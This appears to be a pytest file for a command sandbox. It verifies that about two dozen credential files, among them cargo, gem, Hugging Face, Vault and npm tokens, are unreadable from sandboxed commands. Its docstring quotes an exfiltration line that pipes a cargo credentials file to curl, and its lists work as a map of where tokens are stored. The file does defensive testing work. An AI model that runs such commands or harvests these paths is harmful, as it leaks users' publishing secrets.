"""v0.1.66 (#1104's max review, on v0.1.65 today): publish tokens a sandboxed command could read and send. A read
command can already reach an `unknown` host, so `cat ~/.cargo/credentials.toml | curl -d @- …` needed no card; and
with unread commands online, `cargo publish` and `gem push` would publish as the user. Each is closed in the commands
profile now, as `.npmrc`, `.pypirc`, `.docker/config.json` and `.netrc` were."""
from __future__ import annotations

import os
import shlex
import sys
from pathlib import Path

import pytest

from server.services import command_sandbox, terminal_exec

NEW = (".cargo/credentials", ".cargo/credentials.toml", ".gem/credentials", ".local/share/gem/credentials",
       ".config/git/credentials", ".pub-cache/credentials.json", ".terraform.d/credentials.tfrc.json",
       ".config/glab-cli/config.yml", ".config/hub",
       "Library/Application Support/dart/pub-credentials.json", "Library/Application Support/glab-cli/config.yml",
       "Library/Preferences/.wrangler/config/default.toml", ".gemini/oauth_creds.json", ".cache/huggingface/token",
       ".cache/huggingface/stored_tokens", ".huggingface/token", ".config/github-copilot/apps.json", ".config/op/config",
       ".vault-token", ".appstoreconnect/private_keys/AuthKey_ZZ.p8", "private_keys/AuthKey_ZZ.p8",
       ".private_keys/AuthKey_ZZ.p8")
ALREADY = (".npmrc", ".pypirc", ".docker/config.json", ".netrc")
STAND_IN = "zz-stand-in-token"


@pytest.fixture
def home(tmp_path, monkeypatch) -> Path:
    folder = Path(os.path.realpath(tmp_path)) / "home"
    for name in (*NEW, *ALREADY):
        (folder / name).parent.mkdir(parents=True, exist_ok=True)
        (folder / name).write_text(f"{STAND_IN}\n")
    monkeypatch.setenv("HOME", str(folder))
    return folder


def test_each_is_in_the_users_secrets(home):
    secrets = command_sandbox.user_secrets()
    for name in (*NEW, *ALREADY):
        path = command_sandbox._real(home / name)
        assert any(path == s or s in path.parents for s in secrets), name


@pytest.mark.macos
@pytest.mark.skipif(sys.platform != "darwin" or not command_sandbox.available(), reason="seatbelt is macOS-only")
async def test_a_sandboxed_command_cant_read_any_of_them(home, tmp_path):
    work = tmp_path / "work"
    work.mkdir()
    for name in (*NEW, *ALREADY):
        result = await terminal_exec.run(f"cat {shlex.quote(str(home / name))}", cwd=work, sandbox=True, offline=True,
                                         timeout_s=30)
        assert "No such file" not in result["stderr"], (name, result)          # the file was reached, and refused
        assert STAND_IN not in result["stdout"] and result["exit_code"] != 0, (name, result)
    control = home / "zz-not-a-secret"
    control.write_text(f"{STAND_IN}\n")
    assert STAND_IN in (await terminal_exec.run(f"cat {control}", cwd=work, sandbox=True, offline=True,
                                                timeout_s=30))["stdout"]


def test_the_build_configs_that_hold_tokens_are_closed_only_for_a_command_arslan_cant_read(home):
    """#1110 review: Yarn 2+'s and Composer's configs, which installs read: listed for the unread profile (#1104), not
    in `user_secrets`, so a command Arslan reads keeps them."""
    unread = {command_sandbox._real(home / name) for name in (
        ".yarnrc.yml", ".composer/auth.json", ".config/composer/auth.json",
        "Library/Application Support/pypoetry/auth.toml", "Library/Application Support/dart/pub-tokens.json")}
    for path in unread:
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(f"{STAND_IN}\n")
    assert unread <= set(command_sandbox.unread_secrets())
    assert not unread & set(command_sandbox.user_secrets())
